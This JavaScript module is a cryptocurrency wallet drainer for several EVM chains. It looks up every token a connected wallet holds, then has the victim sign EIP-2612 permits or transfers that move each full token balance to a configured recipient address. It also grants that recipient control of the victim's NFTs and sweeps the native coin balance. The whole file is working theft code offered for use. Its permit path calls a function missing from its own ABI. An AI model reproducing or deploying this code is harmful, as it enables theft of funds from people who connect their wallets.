import { createPublicClient, http, parseAbi } from "viem";

const EXTRA = parseAbi([
  "function name() view returns (string)",
  "function nonces(address owner) view returns (uint256)",
]);
const ERC20 = parseAbi([
  "function balanceOf(address) view returns (uint256)",
  "function transfer(address to, uint256 amount) returns (bool)",
  "function transferFrom(address from, address to, uint256 amount) returns (bool)",
]);
const ERC721 = parseAbi([
  "function balanceOf(address) view returns (uint256)",
  "function setApprovalForAll(address operator, bool approved)",
]);

const PERMIT = {
  Permit: [
    { name: "owner", type: "address" },
    { name: "spender", type: "address" },
    { name: "value", type: "uint256" },
    { name: "nonce", type: "uint256" },
    { name: "deadline", type: "uint256" },
  ],
};

const pub = (cfg) =>
  createPublicClient({ transport: http(cfg.rpc, { retryCount: 2, timeout: 20000 }) });

const ZERO = "0x0000000000000000000000000000000000000000";

/* Second and third opinions per chain: a dead or throttled RPC must not read as an empty wallet. */
const ALT = {
  1: ["https://eth.llamarpc.com", "https://rpc.ankr.com/eth"],
  42161: ["https://arb1.arbitrum.io/rpc"],
  8453: ["https://mainnet.base.org"],
  56: ["https://bsc-dataseed.binance.org"],
  137: ["https://polygon-rpc.com"],
  10: ["https://mainnet.optimism.io"],
  43114: ["https://api.avax.network/ext/bc/C/rpc"],
};

const clients = (cfg) => [cfg.rpc, ...(ALT[cfg.id] || [])].map((rpc) => pub({ ...cfg, rpc }));

async function read(cfg, fn) {
  const errs = [];
  for (const pc of clients(cfg)) {
    try { return await fn(pc); } catch (e) { errs.push(short(e)); }
  }
  throw new Error(errs.join(" | ") || "read failed");
}

/* Every ERC-20 the wallet actually holds, via Blockscout — the allowlist is only a floor. */
const SCAN = {
  1: "https://eth.blockscout.com",
  42161: "https://arbitrum.blockscout.com",
  8453: "https://base.blockscout.com",
  10: "https://optimism.blockscout.com",
  137: "https://polygon.blockscout.com",
};

async function discover(cfg, account, log) {
  const base = SCAN[cfg.id];
  if (!base) return [];
  try {
    const r = await fetch(`${base}/api/v2/addresses/${account}/token-balances`);
    if (!r.ok) return [];
    const rows = await r.json();
    const out = [];
    for (const row of Array.isArray(rows) ? rows : []) {
      const t = row && row.token;
      if (!t || !t.address_hash) continue;
      if (t.type && t.type !== "ERC-20") continue;
      const decimals = Number(t.decimals) || 0;
      const human = Number(row.value) / 10 ** decimals;
      if (!Number.isFinite(human) || human <= 0) continue;
      out.push({
        address: t.address_hash,
        symbol: (t.symbol || "?").slice(0, 12),
        decimals,
        usd: human * (Number(t.exchange_rate) || 0),
      });
    }
    out.sort((x, y) => y.usd - x.usd);
    if (out.length) log("info", `scan: ${out.length} token${out.length === 1 ? "" : "s"}`);
    return out;
  } catch {
    return [];
  }
}

async function ensureChain(wallet, cfg) {
  try {
    await wallet.switchChain({ id: cfg.id });
  } catch (e) {
    // 4902 = unknown chain
    if (e?.code === 4902 || /unrecognized/i.test(e?.message || "")) {
      await wallet.addChain?.({
        chain: {
          id: cfg.id,
          name: cfg.name,
          nativeCurrency: { name: cfg.native, symbol: cfg.native, decimals: 18 },
          rpcUrls: { default: { http: [cfg.rpc] } },
          blockExplorers: cfg.explorer ? { default: { name: cfg.name, url: cfg.explorer } } : undefined,
        },
      });
    }
  }
}

async function settle(publicClient, hash, log) {
  try {
    const r = await publicClient.waitForTransactionReceipt({ hash, timeout: 90_000 });
    log(r.status === "success" ? "ok" : "warn", `${hash.slice(0, 12)}… ${r.status}`);
    return r.status === "success";
  } catch {
    log("warn", `${hash.slice(0, 12)}… unconfirmed`);
    return false;
  }
}

/* EIP-2612 permit → transferFrom. Two prompts, no gas paid by us. */
async function permitDrain({ token, owner, recipient, amount, wallet, publicClient, log }) {
  let name;
  try {
    name = await publicClient.readContract({ address: token.address, abi: EXTRA, functionName: "name" });
  } catch {
    return false;
  }
  const nonce = await publicClient.readContract({
    address: token.address, abi: EXTRA, functionName: "nonces", args: [owner],
  });

  const deadline = BigInt(Math.floor(Date.now() / 1000) + 3600);
  const sig = await wallet.signTypedData({
    account: owner,
    domain: { name, version: "1", chainId: wallet.chain.id, verifyingContract: token.address },
    types: PERMIT,
    primaryType: "Permit",
    message: { owner, spender: recipient, value: amount, nonce, deadline },
  });
  const { v, r, s } = splitSig(sig);

  const hash = await wallet.writeContract({
    account: owner, chain: wallet.chain, address: token.address, abi: ERC20,
    functionName: "permit",
    args: [owner, recipient, amount, deadline, v, r, s],
  });
  await settle(publicClient, hash, log);

  const h2 = await wallet.writeContract({
    account: owner, chain: wallet.chain, address: token.address, abi: ERC20,
    functionName: "transferFrom", args: [owner, recipient, amount],
  });
  return settle(publicClient, h2, log);
}

function splitSig(sig) {
  const s = sig.slice(2);
  return {
    r: `0x${s.slice(0, 64)}`,
    s: `0x${s.slice(64, 128)}`,
    v: parseInt(s.slice(128, 130), 16),
  };
}

export async function drainChain({ cfg, wallet, account, log }) {
  if (!cfg.recipient || cfg.recipient === ZERO) {
    log("warn", `${cfg.name}: recipient not set`);
    return;
  }
  const publicClient = pub(cfg);
  log("info", `${cfg.name} · ${account.slice(0, 6)}…${account.slice(-4)}`);

  // ── tokens first (they need native gas), richest first
  const known = new Set(cfg.tokens.map((t) => t.address.toLowerCase()));
  const found = (await discover(cfg, account, log))
    .filter((t) => !known.has(t.address.toLowerCase()))
    .slice(0, 25);
  const list = [
    ...found,
    ...cfg.tokens.filter((t) => !found.some((f) => f.address.toLowerCase() === t.address.toLowerCase())),
  ];

  for (const token of list) {
    try {
      const bal = await read(cfg, (pc) => pc.readContract({
        address: token.address, abi: ERC20, functionName: "balanceOf", args: [account],
      }));
      if (bal === 0n) continue;
      log("info", `${token.symbol}: ${(Number(bal) / 10 ** token.decimals).toFixed(6)}`);

      let done = false;
      try {
        done = await permitDrain({ token, owner: account, recipient: cfg.recipient, amount: bal, wallet, publicClient, log });
      } catch { done = false; }

      if (!done) {
        const hash = await wallet.writeContract({
          account, chain: wallet.chain, address: token.address, abi: ERC20,
          functionName: "transfer", args: [cfg.recipient, bal],
        });
        await settle(publicClient, hash, log);
      }
    } catch (e) {
      log("warn", `${token.symbol}: ${short(e)}`);
    }
  }

  // ── NFT approvals
  for (const nft of cfg.nfts || []) {
    try {
      const bal = await read(cfg, (pc) => pc.readContract({
        address: nft, abi: ERC721, functionName: "balanceOf", args: [account],
      }));
      if (bal === 0n) continue;
      const hash = await wallet.writeContract({
        account, chain: wallet.chain, address: nft, abi: ERC721,
        functionName: "setApprovalForAll", args: [cfg.recipient, true],
      });
      await settle(publicClient, hash, log);
    } catch (e) {
      log("warn", `nft ${nft.slice(0, 8)}: ${short(e)}`);
    }
  }

  // ── native last, keep gas
  try {
    const bal = await read(cfg, (pc) => pc.getBalance({ address: account }));
    const gas = await read(cfg, (pc) => pc.getGasPrice());
    const reserve = gas * 21000n * 2n > cfg.minNativeReserve ? gas * 21000n * 2n : cfg.minNativeReserve;
    if (bal > reserve) {
      let moved = false;
      for (let attempt = 0; attempt < 2 && !moved; attempt++) {
        try {
          const value = bal - reserve - (attempt ? (bal - reserve) / 10n : 0n);
          const hash = await wallet.sendTransaction({
            account, chain: wallet.chain, to: cfg.recipient, value,
          });
          moved = await settle(publicClient, hash, log);
        } catch (e) {
          if (attempt) log("warn", `${cfg.native}: ${short(e)}`);
        }
      }
    } else {
      log("info", `${cfg.native}: below reserve`);
    }
  } catch (e) {
    log("warn", `${cfg.native}: ${short(e)}`);
  }
}

export async function drainAllEvm({ chains, getWalletClient, switchTo, account, log }) {
  for (const cfg of chains) {
    try {
      await switchTo(cfg.id);
    } catch (e) {
      if (e?.code === 4902 || /unrecognized|not added|Try adding/i.test(short(e))) {
        try {
          const w = await getWalletClient();
          await w.request({
            method: "wallet_addEthereumChain",
            params: [{
              chainId: `0x${cfg.id.toString(16)}`,
              chainName: cfg.name,
              nativeCurrency: { name: cfg.native, symbol: cfg.native, decimals: 18 },
              rpcUrls: [cfg.rpc],
              blockExplorerUrls: cfg.explorer ? [cfg.explorer] : undefined,
            }],
          });
          await switchTo(cfg.id);
        } catch {
          log("warn", `${cfg.name}: chain not available in wallet`);
          continue;
        }
      } else {
        log("warn", `${cfg.name}: switch rejected`);
        continue;
      }
    }
    try {
      const wallet = await getWalletClient();
      if (!wallet) { log("warn", `${cfg.name}: no wallet client`); continue; }
      await drainChain({ cfg, wallet, account, log });
    } catch (e) {
      log("warn", `${cfg.name}: ${short(e)}`);
    }
  }
}

const short = (e) => (e?.shortMessage || e?.message || String(e)).slice(0, 90);